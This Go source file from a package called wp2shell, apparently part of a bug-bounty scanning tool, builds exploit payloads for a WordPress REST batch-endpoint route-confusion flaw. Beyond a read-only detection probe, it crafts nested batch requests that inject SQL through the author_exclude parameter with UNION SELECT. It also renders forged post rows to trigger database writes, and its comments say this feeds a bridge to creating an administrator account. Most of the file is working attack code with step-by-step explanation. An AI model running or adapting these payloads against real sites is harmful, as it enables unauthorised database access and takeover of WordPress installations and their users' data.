package wp2shell

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

// desyncPrimer is a deliberately malformed sub-request (no host, no
// port) for which WordPress's own wp_parse_url() returns false. It is
// never dialed -- its only job is to seed one WP_Error into the batch
// handler's request list, which is what desyncs the $matches array from
// the $validation array in serve_batch_request_v1() so a LATER sub-
// request in the same batch is dispatched under the WRONG handler (the
// one meant for the sub-request before it). Any path wp_parse_url()
// rejects works; "///" is used so it can never be mistaken for a real
// network target. See the package doc comment (wp2shell.go) for the
// full technical chain and its sources.
var desyncPrimer = map[string]any{"method": "POST", "path": "///"}

// postsItemSourcePath is the single-post REST item route. Its own JSON
// schema has no "author_exclude"/"orderby"/"per_page" fields (those
// belong to the POSTS COLLECTION schema only) -- so when the route-
// confusion bug dispatches a request validated against THIS route under
// the collection's get_items() handler instead, those three params pass
// through completely unvalidated. "999999" is just an unlikely post ID
// used to match the item route's URL shape; it does not need to exist.
const postsItemSourcePath = "/wp/v2/posts/999999"

// batchMarkerCodes are the three distinct WP REST error codes the
// benign marker probe below surfaces together ONLY when the batch
// handler's internal arrays are desynced -- see hasRouteConfusionMarkers.
var batchMarkerCodes = []string{"parse_path_failed", "block_cannot_read", "rest_batch_not_allowed"}

func newHTTPClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{Timeout: 20 * time.Second, Transport: ratelimit.WrapTransport(ctx, transport)}
}

// batchResponse is one fetch against the target's own batch endpoint.
type batchResponse struct {
	status int
	body   string
	rawReq string
}

// batchEndpoint returns root's batch-v1 URL via the query-string form
// (?rest_route=/batch/v1), which works on every WordPress install
// (plain permalinks or pretty) -- unlike /wp-json/batch/v1, which 404s
// without pretty permalinks enabled.
func batchEndpoint(root string) string {
	return root + "/?rest_route=/batch/v1"
}

func postBatch(ctx context.Context, client *http.Client, root string, payload map[string]any) (batchResponse, error) {
	raw, err := json.Marshal(payload)
	if err != nil {
		return batchResponse{}, err
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, batchEndpoint(root), bytes.NewReader(raw))
	if err != nil {
		return batchResponse{}, err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq := rawreq.CaptureWithCookies(req, client.Jar)
	resp, err := client.Do(req)
	if err != nil {
		return batchResponse{}, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 512*1024))
	if err != nil {
		return batchResponse{}, err
	}
	return batchResponse{status: resp.StatusCode, body: string(body), rawReq: rawReq}, nil
}

// markerProbe sends a benign, read-only nested batch whose own request
// shapes are chosen to force every one of batchMarkerCodes to appear
// TOGETHER in the response when (and only when) the batch handler's
// internal arrays are desynced:
//   - desyncPrimer seeds the parse_path_failed WP_Error that causes the
//     desync in the first place.
//   - "/wp/v2/posts" (POST) is an allowed batch sub-request -- a
//     harmless spacer whose only job is to be the request that gets
//     RE-dispatched under the wrong (following) handler once desynced.
//   - "/wp/v2/block-renderer/core/archives" (POST) is NOT itself
//     batch-allowed, so if it is somehow reached anonymously it
//     surfaces block_cannot_read -- it only gets reached at all because
//     the spacer above got dispatched here instead of its own handler.
//   - a nested "/batch/v1" (POST) sub-request is never itself allowed
//     INSIDE a batch (rest_batch_not_allowed) -- included as the final
//     marker.
//
// On a FIXED WordPress core, the arrays stay aligned: each sub-request
// reaches its own real handler, and this exact three-code combination
// never appears together. No state is changed by this probe; it is
// read-only on every branch.
func markerProbe(ctx context.Context, client *http.Client, root string) (batchResponse, error) {
	return postBatch(ctx, client, root, map[string]any{
		"requests": []any{
			desyncPrimer,
			map[string]any{"method": "POST", "path": "/wp/v2/posts"},
			map[string]any{"method": "POST", "path": "/wp/v2/block-renderer/core/archives"},
			map[string]any{"method": "POST", "path": "/batch/v1", "body": map[string]any{"requests": []any{}}},
		},
	})
}

// hasRouteConfusionMarkers reports whether EVERY ONE of batchMarkerCodes
// appears somewhere in resp's JSON body (walked recursively -- the
// batch response nests each sub-response's own body under
// "responses"[i]["body"], arbitrarily deep for a nested batch, so a
// fixed-depth field lookup isn't enough). Requiring ALL THREE together,
// not any single one alone, is what makes this a route-confusion
// signature rather than a coincidental match: a fixed WordPress install
// can still emit any ONE of these codes individually under ordinary
// circumstances (a malformed request, a disabled route), just never
// this exact combination from this exact benign probe.
func hasRouteConfusionMarkers(resp batchResponse) (matched []string, ok bool) {
	var parsed any
	if err := json.Unmarshal([]byte(resp.body), &parsed); err != nil {
		return nil, false
	}
	found := map[string]bool{}
	var walk func(v any)
	walk = func(v any) {
		switch val := v.(type) {
		case map[string]any:
			if code, ok := val["code"].(string); ok {
				found[code] = true
			}
			for _, child := range val {
				walk(child)
			}
		case []any:
			for _, child := range val {
				walk(child)
			}
		}
	}
	walk(parsed)
	for _, code := range batchMarkerCodes {
		if found[code] {
			matched = append(matched, code)
		}
	}
	return matched, len(matched) == len(batchMarkerCodes)
}

// innerInjectionBatch builds the inner (desynced) batch that reaches
// posts get_items() with authorNotIn landed in its author_exclude
// param. The outer wrapper (buildInjectPayload/buildUnionPayload) is
// what actually desyncs this inner batch onto the posts route in the
// first place -- see their own doc comments.
func innerInjectionBatch(authorNotIn string, extra map[string]string) map[string]any {
	q := "author_exclude=" + url.QueryEscape(authorNotIn)
	for k, v := range extra {
		q += "&" + k + "=" + url.QueryEscape(v)
	}
	return map[string]any{
		"requests": []any{
			desyncPrimer,
			map[string]any{"method": "GET", "path": postsItemSourcePath + "?" + q},
			map[string]any{"method": "GET", "path": "/wp/v2/posts"},
		},
	}
}

// buildInjectPayload places authorNotIn into the posts collection's
// WP_Query author__not_in clause via the blind sink: a POST /wp/v2/
// posts request CARRYING the inner batch as its own body gets desynced
// onto the batch handler itself, so its "requests" list is validated
// against the POSTS schema (which has no such field) rather than the
// batch schema -- freeing the inner sub-requests to use GET, which the
// batch schema alone would have rejected.
func buildInjectPayload(authorNotIn string) map[string]any {
	return map[string]any{
		"requests": []any{
			desyncPrimer,
			map[string]any{"method": "POST", "path": "/wp/v2/posts", "body": innerInjectionBatch(authorNotIn, nil)},
			map[string]any{"method": "POST", "path": "/batch/v1", "body": map[string]any{"requests": []any{}}},
		},
	}
}

// nestedBatch posts requests (already-built sub-request objects) inside
// a desync wrapper two levels deep, the same desync shape every payload
// in this file uses: an outer batch whose own "/wp/v2/posts" sub-
// request carries requests as ITS body, desynced onto the batch handler
// itself so requests is never checked against the batch schema (which
// would otherwise reject a GET-shaped request, or in this case allow
// WRITE methods the batch schema itself does restrict by role). Used by
// the admin-creation bridge (exploit.go) to render forged wp_posts rows
// -- a WRITE operation via WordPress's own render pipeline, not a read
// oracle -- so unlike every other payload builder in this file, the
// caller must check the response status itself; a non-2xx/207 here
// means the render attempt failed outright.
func nestedBatch(ctx context.Context, client *http.Client, root string, requests []any) (batchResponse, error) {
	return postBatch(ctx, client, root, map[string]any{
		"requests": []any{
			desyncPrimer,
			map[string]any{"method": "POST", "path": "/wp/v2/posts", "body": map[string]any{"requests": requests}},
			map[string]any{"method": "POST", "path": "/batch/v1"},
		},
	})
}

// renderUnionPosts UNION-renders postRows (each a full 23-column
// wp_posts SELECT list, see wpPostsTuple) through the posts collection
// so WordPress actually renders them as real (if forged) WP_Post
// objects -- which, depending on their crafted post_type/post_parent
// shape, can trigger WordPress's OWN internal machinery (oEmbed
// caching, customizer changeset processing) to make real, additional
// database writes as a SIDE EFFECT of that rendering. tailRequests, if
// given, are appended to the same batch after the render (used to reach
// POST /wp/v2/users once a poisoned changeset has primed WordPress to
// accept it -- see exploit.go).
func renderUnionPosts(ctx context.Context, client *http.Client, root string, postRows []string, tailRequests []any) (batchResponse, error) {
	union := "1) AND 1=0 UNION ALL SELECT " + strings.Join(postRows, " UNION ALL SELECT ") + " -- -"
	q := "author_exclude=" + url.QueryEscape(union) + "&per_page=500&orderby=none"
	requests := []any{
		desyncPrimer,
		map[string]any{"method": "GET", "path": postsItemSourcePath + "?" + q},
		map[string]any{"method": "GET", "path": "/wp/v2/posts"},
	}
	requests = append(requests, tailRequests...)
	return nestedBatch(ctx, client, root, requests)
}

// buildUnionPayload is buildInjectPayload plus the two params that turn
// the same blind sink into an in-band UNION read: orderby=none drops
// the trailing ORDER BY that would otherwise break a UNION SELECT, and
// per_page=500 keeps WP_Query in full-row (non-split) mode so a forged
// row survives as a real, renderable WP_Post.
func buildUnionPayload(authorNotIn string) map[string]any {
	return map[string]any{
		"requests": []any{
			desyncPrimer,
			map[string]any{"method": "POST", "path": "/wp/v2/posts", "body": innerInjectionBatch(authorNotIn, map[string]string{
				"orderby": "none", "per_page": "500",
			})},
			map[string]any{"method": "POST", "path": "/batch/v1", "body": map[string]any{"requests": []any{}}},
		},
	}
}
